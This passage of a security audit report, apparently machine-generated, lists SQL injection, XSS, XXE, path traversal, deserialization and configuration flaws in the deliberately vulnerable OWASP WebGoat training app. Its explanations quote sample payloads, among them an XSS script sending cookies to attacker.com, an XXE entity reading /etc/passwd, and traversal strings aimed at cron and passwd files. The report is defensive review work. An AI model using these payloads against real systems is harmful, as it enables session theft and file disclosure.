- **Explanation**: The `SQLException` message (`e.getMessage()`) is embedded directly into an HTML response without sanitization or encoding. Because the SQL query is injectable (line 49), an attacker can craft input that causes a database error whose message reflects attacker-controlled content (e.g., via `EXTRACTVALUE` or `UPDATEXML` in MySQL, or similar techniques). This reflected payload is placed inside an HTML `<span>` tag and rendered in the browser, enabling XSS. The same issue exists at line 91 in the outer `catch` block.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java`:45
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `accountName` parameter (derived from the user-supplied `userid` request parameter) is concatenated directly into the SQL query string without any sanitization or parameterization. Although `login_count` is safely bound via a `PreparedStatement` placeholder (`?`), the `accountName` value is injected as raw SQL. An attacker can supply a crafted `userid` value (e.g., `1 OR 1=1`) to alter the query's logic, extract arbitrary data from the database, or perform destructive operations. The resulting query is then executed via `query.executeQuery()` on line 69, making the injection fully exploitable.

---

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Unescaped Query String in Response

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java`:61
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "Could not parse: "
            + login_count
            + " to a number"
            + "<br> Your query was: "
            + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: The `queryString` variable contains the unsanitized `accountName` (user input), and the result is embedded directly into the HTTP response output with HTML markup (`<br>`). Since the controller uses `@ResponseBody`, the output is returned directly to the browser. An attacker can inject malicious JavaScript through the `userid` parameter (e.g., `<script>alert(document.cookie)</script>`), which will be reflected in the response without encoding. This pattern repeats on lines 82, 90, 97, 104, and 114, all reflecting the tainted `queryString` back to the user.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via String Concatenation in Query

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java`:49
- **CWE**: CWE-89
- **Evidence**:
```java
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are directly concatenated into the SQL query string without any sanitization or use of parameterized queries. An attacker can inject arbitrary SQL through either parameter (e.g., `' OR '1'='1' --`), allowing them to bypass authentication checks, extract all employee records, or execute additional SQL statements against the database.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via Exception Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java`:89
- **CWE**: CWE-79
- **Evidence**:
```java
      } catch (SQLException e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The `SQLException` message is embedded directly into an HTML response without any encoding or sanitization. Because the SQL query is injectable, an attacker can craft input that causes a database error whose message reflects attacker-controlled content (e.g., via `EXTRACTVALUE` or `UPDATEXML` error-based techniques in MySQL, or by triggering errors that echo back injected data). This reflected content is rendered as raw HTML, enabling XSS attacks against other users.

---

### [MEDIUM] Stored XSS via Unescaped Database Content in HTML Table

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java`:118
- **CWE**: CWE-79
- **Evidence**:
```java
          table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Database column values are inserted directly into HTML table cells without any output encoding. If an attacker can store malicious content in the database (e.g., via a SQL injection `INSERT` or through another application feature), that content will execute as JavaScript in the browser of any user who views the query results. This enables persistent XSS.

---

### [MEDIUM] SQL Injection in Access Log Function

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java`:137
- **CWE**: CWE-89
- **Evidence**:
```java
      String logQuery =
          "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
```
- **Explanation**: The `action` parameter (which originates from the user-controlled SQL query string) is concatenated into an `INSERT` statement. Although single quotes are replaced with double quotes on line 132, this is an insufficient defense. An attacker can use backslash-based escape techniques (e.g., `\` in the injected query to escape the closing quote of the preceding value) or exploit database-specific behaviors to break out of the string context and inject arbitrary SQL into the `INSERT` statement, potentially corrupting the log table or executing further malicious statements.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
    String queryInjection =
        "SELECT * FROM employees WHERE last_name = '"
            + name
            + "' AND auth_tan = '"
            + auth_tan
            + "'";
```
- **Explanation**: The `name` and `auth_tan` parameters are taken directly from user input (`@RequestParam`) and concatenated into a SQL query string without any sanitization or use of parameterized queries. An attacker can inject arbitrary SQL commands (e.g., `UPDATE employees SET salary = 999999 WHERE ...`) to modify database records, exfiltrate sensitive data, or perform destructive actions.

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via SQL Exception Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
    return failed(this)
        .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
        .build();
```
- **Explanation**: The application catches a `SQLException` and directly embeds the exception message (`e.getMessage()`) into the HTML response without proper encoding. Since the SQL query is constructed from user input, an attacker can craft a payload that causes a specific SQL error message containing malicious JavaScript (e.g., by injecting a syntax error that echoes part of the input). This script will then be executed in the victim's browser.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Unsafe Deserialization via XStream

- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
Contact contact = null;

try {
  if (!StringUtils.isEmpty(payload)) {
    payload =
        payload
            .replace("+", "")
            .replace("\r", "")
            .replace("\n", "")
            .replace("> ", ">")
            .replace(" <", "<");
  }
  contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: An `XStream` instance is created with no security framework configured (no `XStream.addPermission()` or `allowTypes()` calls) and directly deserializes user-supplied XML from the `payload` request parameter. An attacker can craft a malicious XML payload that instantiates arbitrary classes on the classpath, leading to Remote Code Execution (RCE). The trivial string replacements (removing whitespace around `+`, `\r`, `\n`, `>`, `<`) do not mitigate the vulnerability. This is the classic XStream deserialization attack vector (cf. CVE-2013-7285 and related CVEs).

### [MEDIUM] Information Disclosure via Exception Message Leakage

- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:44`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception ex) {
  return failed(this).feedback("vulnerable-components.close").output(ex.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the deserialization failure is returned directly to the user in the HTTP response. This can leak internal class names, library versions, file paths, and stack-trace details that aid an attacker in crafting more targeted exploitation payloads (e.g., identifying available gadget classes for deserialization attacks).

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: The `field1` request parameter is directly concatenated into the HTML response string (`cart`) without any output encoding or sanitization. The `XSS_PATTERN` check on line 74 is only used to determine if the user has successfully completed the challenge (i.e., whether the input *contains* a script tag), but the unsanitized `cart` string is still returned as the response `output` in both the success (lines 79, 84) and failure (line 89) branches. An attacker can craft a URL with a malicious payload in the `field1` parameter (e.g., `<script>document.location='https://attacker.com/steal?c='+document.cookie</script>`) which will be executed in the victim's browser, enabling session hijacking, credential theft, or defacement.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [MEDIUM] Path Traversal via Unsanitized Username in File Path Construction

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```java
File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
```
- **Explanation**: The `user.getUsername()` value is concatenated directly into a file path without any sanitization or validation. If a username contains path traversal sequences (e.g., `../../etc`), the `targetDirectory` will resolve outside the intended `webGoatHomeDirectory/XXE/` directory. An attacker who can control their username (e.g., through a registration flow or admin action) could cause the application to create directories and write the `secret.txt` file to arbitrary locations on the filesystem. This could lead to overwriting sensitive files or planting attacker-controlled content. The same unsanitized value is also used on line 61 when writing the file.

### [LOW] Information Disclosure via Exception Details in Response

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:85`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this).output(e.toString()).build();
```
- **Explanation**: When XML parsing fails, the raw exception message (`e.toString()`) is returned directly to the user in the HTTP response. This can leak internal implementation details such as class names, parser versions, file paths, or XML structure information that aids an attacker in crafting more effective attacks (e.g., refining XXE payloads or understanding the XML parser configuration).

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) Injection via Conditional Security Controls

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java`:68
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The `parseXml` method conditionally applies security restrictions to the `XMLInputFactory` based on the `securityEnabled` boolean parameter. If this parameter is passed as `false` (or if the application logic allows the user to influence it), the XML parser is instantiated with default settings, which typically allow the resolution of external entities. An attacker can supply a malicious XML payload containing an external entity definition (e.g., `<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>`) to read arbitrary files from the server or perform Server-Side Request Forgery (SSRF). Even if `securityEnabled` is true, the code relies on `XMLInputFactory` properties rather than a fully hardened parser configuration, which may be insufficient depending on the underlying implementation.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [MEDIUM] Information Disclosure via Stack Trace Exposure

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    String error = ExceptionUtils.getStackTrace(e);
    attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: When XML parsing fails (e.g., due to malformed input or a blocked XXE attempt), the full Java stack trace is captured via `ExceptionUtils.getStackTrace(e)` and returned directly to the client in the HTTP response. Stack traces can reveal internal class names, file paths, library versions, and application logic flow, which assists an attacker in reconnaissance and crafting more targeted exploits.

---

### [MEDIUM] XML External Entity (XXE) Injection

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The user-supplied `commentStr` is passed to `comments.parseXml()` for XML parsing. While this is an intentional educational exercise (WebGoat), the code path accepts arbitrary XML from the user and processes it through an XML parser. If the underlying parser in `CommentsCache.parseXml()` does not fully disable external entity resolution (DTD processing, external general entities, external parameter entities), an attacker could read local files, perform SSRF, or cause denial of service. The `checkSolution` method on line 83–93 explicitly checks for filesystem directory names in the parsed output, confirming that the intended vulnerability is XXE-based file disclosure.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [MEDIUM] Information Disclosure via Stack Trace Exposure

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: When XML parsing or comment processing throws an exception, the full stack trace is captured via `ExceptionUtils.getStackTrace(e)` and returned directly to the client in the HTTP response. An attacker can trigger exceptions with crafted XML input to extract internal application details such as class names, library versions, file system paths, and internal logic flow. This information significantly aids in reconnaissance for further targeted attacks.

---

### [MEDIUM] XML External Entity (XXE) Injection

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
        var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: User-supplied XML input (`commentStr`) is parsed without disabling external entity resolution. An attacker can inject malicious XML with external entity declarations (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read arbitrary files from the server, perform Server-Side Request Forgery (SSRF), or cause Denial of Service. While this is an intentionally vulnerable lesson in WebGoat, the pattern demonstrates a real XXE vulnerability class. The `parseXml` method in `CommentsCache` must explicitly disable DTDs and external entities (e.g., via `XMLInputFactory` properties like `IS_SUPPORTING_EXTERNAL_ENTITIES` set to `false`) to prevent exploitation.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal in File Upload via Unsanitized Filename

- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The `multipartFile.getOriginalFilename()` value is taken directly from the client-supplied upload request without any sanitization. An attacker can supply a filename containing path-traversal sequences (e.g., `../../../../etc/cron.d/malicious` or `../../../path/to/other/user/victim_file`). The `Path.resolve()` method does **not** prevent traversal when the argument contains `../` segments—it simply appends them. This allows:
  1. **Arbitrary file overwrite**: `Files.deleteIfExists()` followed by `Files.copy()` lets an attacker overwrite any file writable by the application process.
  2. **Cross-user file injection**: An attacker can write files into other users' upload directories (e.g., `../../otheruser/malware.html`), potentially achieving stored XSS or defacement.
  3. **Remote code execution**: Overwriting configuration files, JSP/JSPX templates, or startup scripts can lead to code execution.

  The fix is to normalize the resolved path and verify it remains within `destinationDir`, or to extract only the filename component (e.g., using `Paths.get(filename).getFileName()`).

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Path Traversal via Unrestricted File-Based Resource Handler

- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` resource handler maps directly to a filesystem directory (`file:///`) using a configurable base path (`fileLocation`) without any path canonicalization or traversal filtering. An attacker can use URL-encoded path-traversal sequences (e.g., `/files/..%252f..%252f..%252fetc/passwd` or `/files/....//....//etc/passwd`) to escape the intended `fileLocation` directory and read arbitrary files from the server's filesystem. Depending on the server OS and Spring's URL normalization behavior, this could expose sensitive configuration files, credentials, source code, or other data stored anywhere on the host. The `UserInterceptor` (line 43) is registered without path exclusions, but if it only checks authentication (not authorization per-resource), any authenticated user can exploit this.

This is the well-known **Spring Static Resource Path Traversal** vulnerability pattern (CVE-2020-5421 family). The fix is to either validate and canonicalize the resolved path against the base directory, or use a `ResourceResolver` that rejects paths containing `..` or that resolve outside the intended root.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [CRITICAL] CSRF Protection Disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is explicitly disabled for the entire application. An attacker can craft a malicious page that, when visited by an authenticated user, performs state-changing requests (e.g., POST to `/files` or `/requests`, or the login form itself for login CSRF) on behalf of the victim. Since the application has no CSRF token validation, the browser will automatically include session cookies with these forged requests, allowing the attacker to upload files, create requests, or perform any other authenticated action without the user's consent.

---

### [CRITICAL] Use of NoOpPasswordEncoder (Plaintext Password Storage)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85-86`
- **CWE**: CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored and compared in plaintext with no hashing or salting. If the database or any data store is compromised (e.g., via SQL injection, backup exposure, or direct access), all user passwords are immediately revealed. Additionally, users who reuse passwords across services are exposed to credential-stuffing attacks. The `NoOpPasswordEncoder` is explicitly documented by Spring Security as insecure and intended only for migration purposes.

---

### [MEDIUM] Unauthenticated File Upload and Request Creation Endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```java
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The POST endpoints `/files` and `/requests` are accessible without authentication. An unauthenticated attacker can upload arbitrary files and create requests. This could be exploited for: (1) hosting malicious content (phishing pages, malware) on the server, (2) disk-space exhaustion / denial of service by uploading large numbers of files, and (3) if uploaded files are served back to users (e.g., via the GET `/files/**` endpoint which is also `permitAll`), this enables stored XSS or malware distribution to victims who access the uploaded content.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] Plaintext Password Storage

- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256
- **Evidence**:
```java
  public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
  }
```
- **Explanation**: The `addUser` method stores the user's password directly into the `WebWolfUser` entity without applying any password-hashing function (e.g., BCrypt via `PasswordEncoder`). This means the password is persisted in plaintext in the database. If an attacker gains read access to the database (e.g., via SQL injection elsewhere, a database backup leak, or direct access), all user passwords are immediately exposed. Additionally, if the same password is reused on other systems, the compromise extends beyond this application.

## src/main/resources/application-webgoat.properties

### [HIGH] Hardcoded Keystore Password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The SSL keystore password has a hardcoded default value of `password`. If the environment variable `WEBGOAT_KEYSTORE_PASSWORD` is not set, the application uses this weak, well-known password. An attacker who obtains the keystore file (`goatkeystore.pkcs12`) can easily decrypt it, extract the private key, and perform man-in-the-middle attacks or decrypt intercepted TLS traffic.

### [MEDIUM] Stack Trace Information Disclosure
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Setting `include-stacktrace` to `always` causes full Java stack traces to be included in HTTP error responses sent to the client. This leaks internal application details including class names, method names, file paths, and library versions, which significantly aids an attacker in reconnaissance and crafting targeted exploits.

### [MEDIUM] Sensitive Actuator Endpoints Exposed
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The Spring Boot actuator exposes the `env` and `configprops` endpoints. The `env` endpoint reveals all environment variables and system properties (which may include secrets, database credentials, and internal configuration). The `configprops` endpoint exposes all `@ConfigurationProperties` beans. Combined with line 81 (`management.endpoint.health.show-details=always`), this provides an attacker with a comprehensive view of the application's internal configuration and secrets.

### [MEDIUM] Hardcoded OAuth Client Credentials
- **File**: `src/main/resources/application-webgoat.properties:84-85`
- **CWE**: CWE-798
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The OAuth2 client ID and client secret for GitHub integration have hardcoded default values (`dummy`). If deployed without setting the environment variables, the OAuth flow will either fail silently or, worse, if these placeholder values happen to match a registered application, could allow authentication bypass or token theft.

### [LOW] Unencrypted HTTP for Application URL
- **File**: `src/main/resources/application-webgoat.properties:47`
- **CWE**: CWE-319
- **Evidence**:
```
webgoat.url=http://${webgoat.host}:${server.port}${server.servlet.context-path}
```
- **Explanation**: The application URL is constructed using `http://` rather than `https://`. Combined with `server.ssl.enabled=false` (line 16), all traffic including session cookies, credentials, and sensitive data is transmitted in plaintext, making it susceptible to interception via network sniffing or man-in-the-middle attacks.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded Credentials in Client-Side JavaScript

- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password `"bm5nhSkxCXZkKRy4"` is hardcoded in client-side JavaScript. Any user can view the page source and extract these credentials, gaining unauthorized access to the application. This completely undermines authentication since the secret is distributed to every visitor's browser.

---

### [MEDIUM] JWT Tokens Stored in localStorage (XSS-Accessible)

- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-1004
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and refresh token are stored in `localStorage`, which is accessible via JavaScript. If an attacker achieves XSS (e.g., through a third-party library vulnerability or injected content), they can exfiltrate both tokens with `localStorage.getItem('access_token')` / `localStorage.getItem('refresh_token')`. The refresh token in particular grants long-term session persistence. Tokens should be stored in `HttpOnly`/`Secure` cookies to mitigate XSS-based theft.

---

### [LOW] Token Refresh Logic Uses Undefined Variables (Broken Token Rotation)

- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:38-39`
- **CWE**: CWE-669
- **Evidence**:
```javascript
localStorage.setItem('access_token', apiToken);
localStorage.setItem('refresh_token', refreshToken);
```
- **Explanation**: The variables `apiToken` and `refreshToken` are never defined or extracted from the server response. This causes a `ReferenceError`, meaning the token refresh flow silently fails. The old (potentially expired) tokens remain in storage, and the refresh token is never rotated. This breaks the intended token rotation security mechanism, allowing a stolen refresh token to remain valid indefinitely.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-Based Cross-Site Scripting (XSS) via Unsanitized HTML Injection

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```javascript
render: function () {
    this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The `render` function retrieves the `content` property from the model and injects it directly into the DOM using jQuery's `.html()` method without any sanitization. If the `content` data is derived from user input or an untrusted source (e.g., via a compromised API response or stored data), an attacker can inject malicious scripts (e.g., `<script>` tags or event handlers) which will be executed in the context of the victim's browser.

### [HIGH] DOM-Based Cross-Site Scripting (XSS) via Server Response Feedback

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```javascript
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
}
```
- **Explanation**: The `renderFeedback` function takes the `feedback` string from the server response, processes it, and renders it using `.html()`. Since the content is treated as HTML, any HTML tags or JavaScript payloads contained within the `feedback` string (which might reflect user input) will be executed. This allows for Stored or Reflected XSS depending on how the server generates the feedback.

### [HIGH] DOM-Based Cross-Site Scripting (XSS) via Server Response Output

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:180`
- **CWE**: CWE-79
- **Evidence**:
```javascript
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
}
```
- **Explanation**: Similar to `renderFeedback`, the `renderOutput` function injects the `output` string from the server response directly into the DOM using `.html()`. If the server's output includes unsanitized user data (common in command injection or SQL injection challenges), the browser will execute any embedded scripts.

### [MEDIUM] DOM-Based Cross-Site Scripting (XSS) in Test Parameter Display

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```javascript
/* for testing */
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: The `showTestParam` function concatenates the `param` argument directly into an HTML string and injects it into the DOM. If `param` is controlled by an attacker (e.g., via URL parameters or other input vectors), they can inject malicious HTML or JavaScript.
